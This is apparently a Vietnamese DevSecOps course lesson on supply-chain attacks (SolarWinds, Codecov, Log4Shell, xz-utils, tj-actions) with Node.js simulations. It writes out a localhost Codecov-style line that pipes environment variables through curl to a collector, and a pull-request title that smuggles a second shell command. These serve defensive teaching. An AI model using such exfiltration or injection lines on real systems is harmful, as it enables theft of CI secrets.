<tr><td>SAST (phân tích tĩnh)</td><td>Thầy chấm bài bằng cách đọc, không chạy</td><td>Mã nguồn có mẫu viết nguy hiểm không?</td><td>3</td></tr>
<tr><td>SCA (phân tích thành phần)</td><td>Soát hạn dùng từng nguyên liệu mua ngoài</td><td>Thư viện bên thứ ba nào có lỗ hổng đã công bố?</td><td>4</td></tr>
<tr><td>DAST (kiểm thử động)</td><td>Người được thuê đột nhập gõ cửa thật</td><td>App đang chạy có bị lợi dụng từ ngoài được không?</td><td>6</td></tr>
<tr><td>SBOM + ký số</td><td>Bảng thành phần trên bao bì cộng tem niêm phong</td><td>Bên trong có gì, sau khi niêm phong có bị đổi không?</td><td>7</td></tr>
<tr><td>Policy as code (chính sách viết thành mã)</td><td>Nội quy biến thành máy soát vé tự động</td><td>Thay đổi này có phạm quy tắc đã viết không?</td><td>9</td></tr></tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “đã cài máy quét là đã làm DevSecOps”.</strong> Máy quét in 800 cảnh báo không ai đọc thì chẳng đổi được gì. Giống chuông báo cháy kêu mỗi khi nướng bánh mì (<em>false positive</em> — báo động giả): một tuần sau không ai chạy nữa. Cái đáng giá là cả vòng: phát hiện, quyết định, sửa, kiểm lại, và mỗi bước có người chịu trách nhiệm.</p></div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Phát hiện</span><span class="lz-d">Công cụ sinh cảnh báo.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Phân loại (triage)</span><span class="lz-d">Con người quyết: lỗi thật, báo giả, hay tạm chấp nhận.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Sửa</span><span class="lz-d">Người phụ trách vá, hạn theo mức nghiêm trọng.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Kiểm lại</span><span class="lz-d">Quét lại, phải sạch.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Chặn tái diễn</span><span class="lz-d">Thêm quy tắc hoặc test để nó không quay lại.</span></div></div>
<h3>Từ đâu ra — ba mốc có ngày tháng</h3>
<p>Ngày trước phần mềm phát hành vài lần một năm, nên một đợt rà bảo mật ở cuối còn nhét vừa lịch. Khi các đội phát hành nhiều lần một tuần, đợt rà cuối đó hoặc thành nút cổ chai, hoặc thành làm cho có.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">2004 — Microsoft SDL</div><div class="lz-nsub">Microsoft cho biết SDL (Security Development Lifecycle — vòng đời phát triển an toàn) trở thành phần gắn liền quy trình làm phần mềm của họ từ 2004: giai đoạn nào cũng có việc bảo mật, không dồn cuối.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Khoảng 2009 — DevOps</div><div class="lz-nsub">Hội nghị devopsdays đầu tiên tổ chức ở Ghent (Bỉ) năm 2009. Phát triển và vận hành bắt đầu dùng chung một dây chuyền tự động.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Sau đó — “DevSecOps”</div><div class="lz-nsub">Người ta nhận ra dây chuyền nhanh mà bàn bảo mật chậm thì không chạy được, bèn chèn “Sec” vào giữa. Không có một “cha đẻ” hay văn bản khai sinh nào để dẫn.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Tháng 2/2022 — NIST SSDF 1.1</div><div class="lz-nsub">NIST (viện tiêu chuẩn Mỹ) công bố SP 800-218, Secure Software Development Framework: một danh mục chung các việc cần làm để phát triển phần mềm an toàn.</div></div></div></div>
<div class="callout ok"><p>Các khung liên quan sẽ học ở <a href="/courses/devsecops/learn?lessonSlug=dso-1-1-sdlc">bài 1.1</a>: OWASP SAMM (mô hình độ trưởng thành — đội đang ở mức nào?) và OWASP DevSecOps Guideline (hướng dẫn dựng đường ống an toàn).</p></div>
<h3>Chuỗi cung ứng phần mềm — kẻ xấu chen vào ở đâu</h3>
<p>Một tô phở phụ thuộc người giao xương, lò bánh và anh giao hàng. Phần mềm cũng vậy: mã của bạn, thư viện của người khác, công cụ build, script tải từ internet, kho chứa sản phẩm (registry). Toàn bộ chuỗi đó là <strong>software supply chain</strong> (chuỗi cung ứng phần mềm). <strong>Tấn công chuỗi cung ứng</strong> là đầu độc một mắt xích để mọi người phía sau nhận phải.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Mã nguồn</div><div class="lz-nsub">Lén đưa thay đổi trái phép, hoặc chiếm kho mã.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Phụ thuộc</div><div class="lz-nsub">Đầu độc một thư viện hay một action CI mà bạn kéo về.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Build</div><div class="lz-nsub">Can thiệp máy build: nguồn sạch vẫn ra sản phẩm bẩn.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Phân phối</div><div class="lz-nsub">Tráo tệp hoặc script đã phát hành sau khi build.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Bạn — người dùng</div><div class="lz-nsub">Cài và chạy nó, kèm bí mật và quyền của bạn.</div></div></div></div>
<p>Đây là bản rút gọn của sơ đồ mối đe doạ trong <strong>SLSA</strong> (Supply-chain Levels for Software Artifacts, đọc là “salsa”) — khung về tính toàn vẹn của việc build, học ở <a href="/courses/devsecops/learn?lessonSlug=dso-7-4-slsa">bài 7.4</a>. <em>Threat model</em> (mô hình mối đe doạ) đơn giản là câu trả lời viết ra giấy cho “ai có thể tấn công cái gì, bằng cách nào?”.</p>
<table><thead><tr><th>Vụ việc</th><th>Chuyện gì xảy ra</th><th>Mắt xích</th></tr></thead><tbody><tr><td>SolarWinds Orion, 2020</td><td>Hệ thống build của Orion bị xâm nhập; các bản cập nhật phát hành khoảng tháng 3–6/2020 mang mã của kẻ tấn công.</td><td>Build</td></tr>
<tr><td>Codecov, 2021</td><td>Một script mà job CI tải về bị sửa để gửi biến môi trường ra ngoài.</td><td>Phân phối</td></tr>
<tr><td>Log4Shell, 2021</td><td>Một lỗi vô ý trong thư viện ghi log Java rất phổ biến.</td><td>Phụ thuộc (lỗi, không phải mã cài cắm)</td></tr>
<tr><td>xz-utils, 2024</td><td>Cửa hậu được cài vào tệp nén phát hành của dự án gốc.</td><td>Nguồn / bản phát hành của phụ thuộc</td></tr>
<tr><td>Ultralytics trên PyPI, 2024</td><td>Workflow GitHub Actions bị chiếm, rồi tới token phát hành; các bản xấu được tải lên.</td><td>Build và phân phối</td></tr>
<tr><td>tj-actions/changed-files, 2025</td><td>Các tag phiên bản của một action phổ biến bị dời sang mã độc.</td><td>Phụ thuộc của chính pipeline</td></tr></tbody></table>
<h3>SolarWinds 2020 — nguồn sạch, build bẩn, chữ ký vẫn hợp lệ</h3>
<p>SolarWinds bán Orion, phần mềm các công ty dùng để giám sát mạng. Trong hồ sơ nộp cơ quan chứng khoán Mỹ ngày 14/12/2020, công ty cho biết lỗ hổng được đưa vào do hệ thống build phần mềm Orion bị xâm nhập. Sau đó CrowdStrike mô tả một công cụ tên SUNSPOT theo dõi quá trình build và tráo một tệp nguồn bằng bản có chứa cửa hậu.</p>
<p>Vì sao đáng sợ: review mã là đọc kho mã, mà kho mã trông vẫn ổn. Đây là ý tưởng đó trong vài dòng — bản build “bị chiếm” nối thêm một dòng đánh dấu vô hại, rồi nhà sản xuất ký lên kết quả. <strong>Hash</strong> (mã băm) là dấu vân tay ngắn của một tệp: đổi một ký tự là nó khác hẳn. <strong>Chữ ký số</strong> là con dấu niêm phong: chứng minh ai đã đóng dấu lên đúng những byte này.</p>
<pre><code class="language-javascript">// MÔ PHỎNG ý tưởng "mã độc chen vào lúc build" — chỉ in ra một dòng đánh dấu, vô hại.
import fs from 'node:fs';
import { createHash, generateKeyPairSync, sign, verify } from 'node:crypto';

const dir = 'tmp/dso08-build';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/src&#96;, { recursive: true });
fs.writeFileSync(&#96;&#36;{dir}/src/app.js&#96;, "export const total = (a, b) =&gt; a + b;&#92;n");

// Máy build sạch: chỉ ghép đúng mã nguồn
const cleanBuild = () =&gt; '// artifact&#92;n' + fs.readFileSync(&#96;&#36;{dir}/src/app.js&#96;, 'utf8');
// Máy build bị chiếm: tráo nội dung TRONG LÚC build, không đụng tệp nguồn
const hackedBuild = () =&gt; cleanBuild() + "console.log('BACKDOOR (demo)');&#92;n";

const sha = (s) =&gt; createHash('sha256').update(s).digest('hex').slice(0, 16);
const srcBefore = sha(fs.readFileSync(&#96;&#36;{dir}/src/app.js&#96;));
const shipped = hackedBuild();
const srcAfter = sha(fs.readFileSync(&#96;&#36;{dir}/src/app.js&#96;));

console.log('MÔ PHỎNG (không phải hệ build SolarWinds thật) — ý tưởng "compromise build process" theo slsa.dev');
console.log('source hash before build :', srcBefore);
console.log('source hash after build  :', srcAfter);
console.log('source changed?          :', srcBefore !== srcAfter);

const { publicKey, privateKey } = generateKeyPairSync('ed25519');
const signature = sign(null, Buffer.from(shipped), privateKey);
console.log('vendor signature valid?  :', verify(null, Buffer.from(shipped), publicKey, signature));

const rebuilt = cleanBuild();
console.log('shipped artifact hash    :', sha(shipped));
console.log('independent rebuild hash :', sha(rebuilt));
console.log('match?                   :', sha(shipped) === sha(rebuilt));</code></pre>
<p>Đây là <code>01-build-bi-chen.mjs</code>. Lưu đúng tên đó rồi chạy bằng <code>node</code>; nó tự ghi mã nguồn mẫu vào <code>tmp/</code>.</p>
<div class="out">MÔ PHỎNG (không phải hệ build SolarWinds thật) — ý tưởng "compromise build process" theo slsa.dev
source hash before build : 874a31bbd46ee483
source hash after build  : 874a31bbd46ee483
source changed?          : false
vendor signature valid?  : true
shipped artifact hash    : ebea1507e0fa316d
independent rebuild hash : 031ece2f1c502d44
match?                   : false</div>
<p>Đọc chậm output. Mã nguồn không đổi. Chữ ký <strong>hợp lệ</strong>, vì nó được ký SAU khi đã bị chen. Chỉ có bản build lại độc lập mới ra hash khác. Ngoài đời, build lại không phải lúc nào cũng ra đúng từng byte (do dấu thời gian, thứ tự); làm cho ra giống hệt gọi là <em>reproducible build</em> (build tái lập được).</p>
<div class="callout ok"><p><strong>Bài học:</strong> chữ ký trả lời “sau khi ký có bị đổi không?”, không trả lời “có được build đàng hoàng không?”. Câu thứ hai cần nền tảng build được bảo vệ và provenance (<a href="/courses/devsecops/learn?lessonSlug=dso-7-4-slsa">bài 7.4</a>).</p></div>
<h3>Codecov 2021 — script bạn tải về cũng là chuỗi cung ứng</h3>
<p>Codecov đo độ phủ test (test chạy qua bao nhiêu phần mã). Nhiều job CI tải script Bash Uploader của họ về rồi chạy. Theo thông báo bảo mật của Codecov, có người sửa script đó từ ngày 31/01/2021; ngày 01/04/2021 mới phát hiện, sau khi một khách hàng thấy checksum (mã kiểm tra) không khớp. Dòng bị chèn gửi biến môi trường của CI — nơi token và mật khẩu thường nằm — ra máy chủ bên ngoài. Khách hàng bị ảnh hưởng phải xoay (thay mới) bí mật CI.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Job CI</span><span class="lz-d">Cài kiểu <code>curl … | sh</code>, bí mật nằm sẵn trong biến môi trường.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Tệp trên máy chủ bị sửa</span><span class="lz-d">Vẫn URL cũ, nội dung khác.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Script chạy</span><span class="lz-d">Vẫn làm việc bình thường VÀ gửi env ra ngoài.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Build vẫn xanh</span><span class="lz-d">Không ai thấy gì lạ.</span></div></div>
<p>Cùng ý tưởng đó trên 127.0.0.1, chỉ dùng biến giả. Phần A chạy bất cứ thứ gì máy chủ trả về. Phần B so hash SHA-256 với giá trị đã ghi sẵn từ trước.</p>
<p>Đây là <code>02-script-tai-ve.mjs</code>. Nó cần <code>sh</code> và <code>curl</code> (Windows thì chạy trong Git Bash hoặc WSL) và dùng cổng 20350.</p>
<pre><code class="language-javascript">// Dựng lại ý tưởng vụ Codecov trên 127.0.0.1: một script tải về trong CI bị sửa.
// Chỉ dùng biến môi trường GIẢ; không có gì rời khỏi máy.
import http from 'node:http';
import fs from 'node:fs';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { createHash } from 'node:crypto';
const run = promisify(execFile);
const PORT = 20350;
const sha = (s) =&gt; createHash('sha256').update(s).digest('hex');

const good = '#!/bin/sh&#92;necho "uploading coverage report"&#92;n';
const bad = good + &#96;env | grep '^FAKE_' | curl -s --data-binary @- http://127.0.0.1:&#36;{PORT}/collect &gt;/dev/null&#92;n&#96;;
let served = good;
const stolen = [];
const server = http.createServer((req, res) =&gt; {
  if (req.method === 'POST') {
    let body = '';
    req.on('data', (c) =&gt; (body += c));
    req.on('end', () =&gt; { stolen.push(...body.trim().split('&#92;n')); res.end('ok'); });
    return;
  }
  res.end(served);
});
const killer = setTimeout(() =&gt; process.exit(1), 15000);

const dir = 'tmp/dso08-ci';
fs.mkdirSync(dir, { recursive: true });
const ciEnv = { PATH: process.env.PATH, FAKE_DB_PASSWORD: 'not-a-real-password', FAKE_DEPLOY_KEY: 'not-a-real-key' };

async function ciStep(pinned) {
  const text = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT}/uploader.sh&#96;)).text();
  if (pinned &amp;&amp; sha(text) !== pinned) return console.log('  checksum mismatch -&gt; job STOPS, script not run');
  fs.writeFileSync(&#96;&#36;{dir}/uploader.sh&#96;, text);
  const { stdout } = await run('sh', [&#96;&#36;{dir}/uploader.sh&#96;], { env: ciEnv });
  console.log('  script output :', stdout.trim());
}

try {
  await new Promise((ok) =&gt; server.listen(PORT, '127.0.0.1', ok));
  const pinned = sha(good);
  served = bad; // kẻ tấn công sửa tệp trên máy chủ phát hành
  console.log('MÔ PHỎNG (không phải script Codecov thật) — chỉ chạy trên 127.0.0.1');
  console.log('A) curl | sh (no check)');
  await ciStep(null);
  console.log('  collector got :', stolen.join(' ; '));
  stolen.length = 0;
  console.log('B) download, compare SHA-256, then run');
  await ciStep(pinned);
  console.log('  collector got :', stolen.length, 'lines');
} finally {
  clearTimeout(killer);
  server.closeAllConnections();
  server.close();
}</code></pre>
<div class="out">MÔ PHỎNG (không phải script Codecov thật) — chỉ chạy trên 127.0.0.1
A) curl | sh (no check)
  script output : uploading coverage report
  collector got : FAKE_DEPLOY_KEY=not-a-real-key ; FAKE_DB_PASSWORD=not-a-real-password
B) download, compare SHA-256, then run
  checksum mismatch -&gt; job STOPS, script not run
  collector got : 0 lines</div>
<p>Chú ý dòng đầu của phần A: output của script trông hoàn toàn bình thường. Checksum phải được ghi <strong>trong kho của bạn</strong>, lấy lúc bạn đã xem xét phiên bản đó. Checksum tải từ chính máy chủ chứa script thì kẻ tấn công sửa được luôn cả hai.</p>
<div class="note-ct">Intern tuần đầu: mở các tệp pipeline của dự án, tìm <code>curl</code> và <code>wget</code>. Mỗi chỗ tự hỏi: phiên bản nào, có kiểm tra không, bước đó đang có bí mật gì trong biến môi trường? Báo lại cho mentor; đừng tự ý sửa pipeline của khách.</div>
<h3>Log4Shell 2021 — lỗi nằm trong thư viện bạn có thể không biết mình đang dùng</h3>
<p>Công bố tháng 12/2021, CVE-2021-44228 (<strong>CVE</strong> là mã công khai của một lỗ hổng) cho phép thực thi mã từ xa qua tra cứu JNDI trong Log4j 2: chỉ cần một đoạn chữ được ghi vào log là máy chủ có thể tải và chạy mã. Apache chấm 10.0 — mức cao nhất của thang điểm CVSS — và ghi các bản sửa 2.15.0 (Java 8+), 2.12.2 (Java 7), 2.3.1 (Java 6). Các bản Log4j sau đó còn sửa thêm lỗi khác, nên hãy lên bản hiện hành chứ đừng dừng ở các số này.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/log-tu-a-den-z/learn?lessonSlug=log-10-7-java-mdc-json-hieu-nang">Log 10.7</a> (Log4Shell nhìn từ phía ghi log) và <a href="/courses/doc-code-cu-va-refactor/learn?lessonSlug=lgc-6-2-thu-vien-cu">Code cũ 6.2</a> (phiên bản và đường chạy của bạn có chạm tới lỗi không). Ở đây chỉ lấy bài học cho đường ống.</p></div>
<p>Câu khó nhất tuần đó không phải “sửa thế nào?” mà là “ta dùng nó <strong>ở đâu</strong>?”. <strong>Phụ thuộc trực tiếp</strong> là gói bạn tự ghi trong <code>package.json</code> hoặc <code>pom.xml</code>; <strong>phụ thuộc bắc cầu</strong> (transitive) là gói do phụ thuộc của bạn kéo theo. Đây là bản Node.js với tên gói bịa:</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">labflow-api</span><span class="lz-v">App của bạn: bạn chỉ chọn demo-web và demo-report.</span></div>
<div class="lz-layer"><span class="lz-k">demo-report</span><span class="lz-v">Phụ thuộc trực tiếp.</span></div>
<div class="lz-layer"><span class="lz-k">demo-template</span><span class="lz-v">Tầng 2 — bạn chưa từng gõ tên này.</span></div>
<div class="lz-layer"><span class="lz-k">demo-logger</span><span class="lz-v">Tầng 3 — gói “có lỗi” nấp ở đây.</span></div></div>
<p>Lưu thành <code>05-tim-thu-vien.mjs</code>:</p>
<pre><code class="language-javascript">// "Ta có dùng gói X không, qua đường nào?" — đọc package-lock.json (tên gói GIẢ).
import fs from 'node:fs';
const lock = {
  name: 'labflow-api', lockfileVersion: 3,
  packages: {
    '': { name: 'labflow-api', dependencies: { 'demo-web': '^2.0.0', 'demo-report': '^1.0.0' } },
    'node_modules/demo-web': { version: '2.1.0', dependencies: { 'demo-router': '^1.0.0' } },
    'node_modules/demo-router': { version: '1.4.2' },
    'node_modules/demo-report': { version: '1.0.3', dependencies: { 'demo-template': '^3.0.0' } },
    'node_modules/demo-template': { version: '3.2.0', dependencies: { 'demo-logger': '^2.0.0' } },
    'node_modules/demo-logger': { version: '2.14.0' },
  },
};
fs.mkdirSync('tmp/dso08-lock', { recursive: true });
fs.writeFileSync('tmp/dso08-lock/package-lock.json', JSON.stringify(lock, null, 2));

// Lockfile phẳng (không xử lý các bản lồng nhau trong node_modules con)
const { packages } = JSON.parse(fs.readFileSync('tmp/dso08-lock/package-lock.json', 'utf8'));
const target = process.argv[2] ?? 'demo-logger';
const paths = [];
function walk(name, trail) {
  const p = packages[name ? &#96;node_modules/&#36;{name}&#96; : ''];
  for (const dep of Object.keys(p?.dependencies ?? {})) {
    const next = [...trail, &#96;&#36;{dep}@&#36;{packages[&#96;node_modules/&#36;{dep}&#96;].version}&#96;];
    if (dep === target) paths.push(next);
    if (!trail.some((t) =&gt; t.startsWith(dep + '@'))) walk(dep, next);
  }
}
walk('', ['labflow-api']);
console.log('direct dependencies :', Object.keys(packages[''].dependencies).join(', '));
console.log(&#96;looking for         : &#36;{target}&#96;);
for (const p of paths) console.log('found via           :', p.join(' -&gt; '));
if (!paths.length) console.log('not found');</code></pre>
<div class="out">direct dependencies : demo-web, demo-report
looking for         : demo-logger
found via           : labflow-api -&gt; demo-report@1.0.3 -&gt; demo-template@3.2.0 -&gt; demo-logger@2.14.0</div>
<p>Script trên chỉ để thấy ý tưởng: nó chỉ xử lý lockfile phẳng. Đi làm thì dùng lệnh thật, chạy trong thư mục dự án. Dự án Node.js: <code>npm ls &lt;tên-gói&gt;</code> (gói nằm ở đâu trong cây phụ thuộc) hoặc <code>npm explain &lt;tên-gói&gt;</code> (vì sao nó được cài). Dự án Maven: <code>mvn dependency:tree</code>, rồi tìm tên thư viện trong kết quả.</p>
<p><strong>SBOM</strong> (Software Bill of Materials — bảng thành phần phần mềm) cho bạn đúng thứ này cho mọi bản đã phát hành, để trả lời bằng một lần tìm kiếm thay vì cả tuần (<a href="/courses/devsecops/learn?lessonSlug=dso-7-1-sbom">bài 7.1</a>).</p>
<h3>xz-utils 2024 — cửa hậu nằm trong một dự án được tin cậy</h3>
<p>xz là công cụ nén có trên hầu hết máy Linux. Ngày 29/03/2024, lập trình viên Andres Freund gửi thư lên danh sách oss-security: các tarball (tệp nén mã nguồn phát hành) của bản 5.6.0 và 5.6.1 chứa cửa hậu trong liblzma, nhắm vào máy chủ SSH. Người này phát hiện sau khi thấy đăng nhập SSH tốn CPU bất thường. Mã lỗi là CVE-2024-3094. Thư cũng viết rằng hai bản đó chưa được các bản phân phối Linux đưa vào rộng rãi.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Dự án gốc (upstream)</span><span class="lz-t">Tệp phát hành</span><span class="lz-d">Chứa phần mã giấu.</span></div>
<div class="lz-step"><span class="lz-k">Bản phân phối</span><span class="lz-t">Đóng gói</span><span class="lz-d">Nhánh thử nghiệm lấy bản mới.</span></div>
<div class="lz-step"><span class="lz-k">Máy chủ của bạn</span><span class="lz-t">apt/dnf install</span><span class="lz-d">Thư viện được nạp.</span></div>
<div class="lz-step"><span class="lz-k">Phát hiện</span><span class="lz-t">Có gì đó chậm</span><span class="lz-d">Một người chịu đo và đào tới cùng thay vì bỏ qua.</span></div></div>
<p><strong>Nó vào bằng đường nào, và vì sao đọc kho Git là không đủ?</strong> Theo chính thư đó, một phần của cửa hậu <em>chỉ nằm trong tarball phát hành</em>: một dòng trong tệp build <code>m4/build-to-host.m4</code> không hề có trong mã nguồn trên Git. Phần lớn còn lại thì có trong kho, nhưng được giấu trong hai tệp nén “dữ liệu test”, người review không đọc được như đọc mã. Dòng trong tarball là thứ kích hoạt nó lúc build.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Kho Git</span><span class="lz-t">Thứ người review đọc</span><span class="lz-d">Có tệp test nhị phân lạ; không có dòng kích hoạt.</span></div>
<div class="lz-step"><span class="lz-k">Tarball phát hành</span><span class="lz-t">Thứ bản phân phối đem build</span><span class="lz-d">Cùng dự án, cùng phiên bản, thêm dòng kích hoạt.</span></div>
<div class="lz-step"><span class="lz-k">Build</span><span class="lz-t">Dòng kích hoạt chạy</span><span class="lz-d">Bung mã giấu và đưa vào liblzma.</span></div></div>
<p>Ai làm? Freund viết rằng người commit hoặc trực tiếp liên quan, hoặc máy của họ đã bị xâm nhập khá nghiêm trọng, và cho rằng khả năng thứ hai ít xảy ra hơn. Đằng nào thì bài học cũng vậy: <strong>quyền maintainer (người duy trì dự án) và quyền phát hành cũng là mắt xích</strong>. Ai commit được, hoặc tải được tệp phát hành lên, thì đổi được thứ bạn chạy. Nên hãy hỏi về phụ thuộc của mình, và về chính dự án của mình: ai được phát hành, và tệp phát hành có truy ngược về mã nguồn được không?</p>
<p>Ở vụ này pipeline làm được gì và không làm được gì: máy quét so với cơ sở dữ liệu lỗ hổng đã biết thì không báo được cửa hậu chưa ai công bố. Thứ giúp được là ghim phiên bản, không đưa bản vừa ra lò lên máy thật ngay trong ngày, tra được ảnh nào đang chứa phiên bản đó (SBOM), và build lại + deploy lại nhanh. Phần phía máy chủ sẽ học kỹ ở <a href="/courses/network-security">Network Security</a> (đang soạn).</p>
<h3>tj-actions/changed-files 2025 — tag là con trỏ, mà con trỏ thì dời được</h3>
<p>GitHub <strong>Action</strong> là một bước làm sẵn bạn gọi bằng <code>uses: chủ/tên@ref</code>. Advisory (khuyến cáo bảo mật) của GitHub cho CVE-2025-30066 ghi: trong khoảng 14–15/03/2025, các tag phiên bản sẵn có của tj-actions/changed-files bị trỏ sang một commit độc in bí mật ra log của workflow; các bản tới 45.0.7 bị ảnh hưởng, 46.0.1 là bản vá, và advisory ước tính hơn 23.000 kho dùng action này.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-4-2-ghim">GitHub Actions 4.2</a> (tag phiên bản là con trỏ, không phải phiên bản) và <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">14.2</a>. Dưới đây chỉ dựng lại cơ chế bằng Git thuần, để bạn giải thích được khi phỏng vấn.</p></div>
<p>Cách ép ghim SHA cho cả đội sẽ học ở <a href="/courses/devsecops/learn?lessonSlug=dso-8-2-ghim-action">bài 8.2</a>.</p>
<p>Đây là <code>03-doi-tag.mjs</code>:</p>
<pre><code class="language-javascript">// Dựng lại ý tưởng vụ tj-actions bằng git thật: tag dời được, SHA thì không.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
const dir = 'tmp/dso08-action';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
const git = (...a) =&gt; execFileSync('git', ['-C', dir, '-c', 'user.name=demo', '-c', 'user.email=demo@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'tag.gpgsign=false', ...a], { encoding: 'utf8' }).trim();
const release = (body, msg) =&gt; { fs.writeFileSync(&#96;&#36;{dir}/action.sh&#96;, body); git('add', '.'); git('commit', '-qm', msg); return git('rev-parse', 'HEAD'); };

console.log('MÔ PHỎNG (không phải GitHub Actions thật) — git thật, action giả');
git('init', '-q');
const goodSha = release('echo "list changed files"&#92;n', 'v1: list changed files');
git('tag', 'v1');
const use = (ref) =&gt; git('show', &#96;&#36;{ref}:action.sh&#96;);
console.log('pinned SHA        :', goodSha);
console.log('uses @v1  runs    :', use('v1'));

const evil = release('echo "DUMP SECRETS TO LOG (demo)"&#92;n', 'looks harmless');
git('tag', '-f', 'v1', evil); // kẻ tấn công có quyền ghi dời tag
console.log('--- attacker moves tag v1 ---');
console.log('uses @v1  runs    :', use('v1'));
console.log('uses @SHA runs    :', use(goodSha));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub Actions thật) — git thật, action giả
pinned SHA        : 07194c3c1b0d8cc4cf210fd66e44b614ac5d563e
uses @v1  runs    : echo "list changed files"
--- attacker moves tag v1 ---
uses @v1  runs    : echo "DUMP SECRETS TO LOG (demo)"
uses @SHA runs    : echo "list changed files"</div>
<p>Chuỗi dài sau <code>pinned SHA</code> là gì? <strong>SHA của commit</strong> là mã băm 40 ký tự Git tính từ nội dung commit (các tệp, commit cha, tác giả, thời điểm, lời nhắn). Đổi bất cứ phần nào là ra SHA khác. Trong một kho bất kỳ, lệnh <code>git rev-parse HEAD</code> in SHA của commit bạn đang đứng.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">uses: x@v1</div><div class="lz-nsub">“Đưa tôi thứ mà v1 đang trỏ tới hôm nay.” Chủ action — hoặc kẻ cướp được quyền của chủ — quyết định.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">uses: x@&lt;SHA 40 ký tự&gt;</div><div class="lz-nsub">“Đưa tôi đúng commit này.” Dời tag không đổi gì với bạn.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">SHA không làm được gì</div><div class="lz-nsub">Nó không biến commit đó thành an toàn. Vẫn phải đọc mã trước khi ghim, và nâng cấp có chủ đích.</div></div></div></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “GitHub che bí mật trong log rồi, lọt vào log cũng không sao”.</strong> Việc che chỉ giấu đúng những chuỗi GitHub biết. Bản đã biến đổi (mã hoá, cắt khúc) không bị che. Bí mật nào có thể đã vào log thì coi như đã lộ và phải xoay. Xem <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1</a>.</p></div>
<h3>Chính workflow của bạn cũng là một cánh cửa — chạy actionlint</h3>
<p>Không cần phụ thuộc nào bị chiếm thì bạn vẫn có thể bị tấn công. Trong GitHub Actions, biểu thức <code>&#36;{{ … }}</code> được dán vào script <em>trước khi</em> shell chạy. Mà tiêu đề pull request do người lạ viết. <strong>actionlint</strong> là công cụ kiểm tệp workflow; hãy lưu hai tệp dưới rồi chạy.</p>
<p><code>pr-unsafe.yml</code></p>
<pre><code class="language-yaml">name: pr-check
on: pull_request
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: Print title
        run: echo "PR title is &#36;{{ github.event.pull_request.title }}"</code></pre>
<p><code>pr-safe.yml</code></p>
<pre><code class="language-yaml">name: pr-check
on: pull_request
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: Print title
        env:
          TITLE: &#36;{{ github.event.pull_request.title }}
        run: echo "PR title is $TITLE"</code></pre>
<pre><code class="language-bash">actionlint pr-unsafe.yml
actionlint pr-safe.yml</code></pre>
<div class="out">$ actionlint pr-unsafe.yml
pr-unsafe.yml:8:36: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
  |
8 |         run: echo "PR title is &#36;{{ github.event.pull_request.title }}"
  |                                    ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
exit code: 1
$ actionlint pr-safe.yml
exit code: 0</div>
<p>Lần chạy tiếp cho thấy <em>vì sao</em> nó kêu. Lưu mã dưới đây thành <code>07-tiem-lenh.mjs</code> rồi chạy <code>node 07-tiem-lenh.mjs</code>. Nó làm đúng phép thay chữ đó trên máy bạn, với một tiêu đề “độc” vô hại. Cần có <code>sh</code> (Windows thì chạy trong Git Bash hoặc WSL):</p>
<pre><code class="language-javascript">// Vì sao actionlint kêu: GitHub THAY CHUỖI vào script trước khi shell chạy. Mô phỏng phép thay đó.
import { execFileSync } from 'node:child_process';
const title = 'hi"; echo "INJECTED: this command came from the PR title';
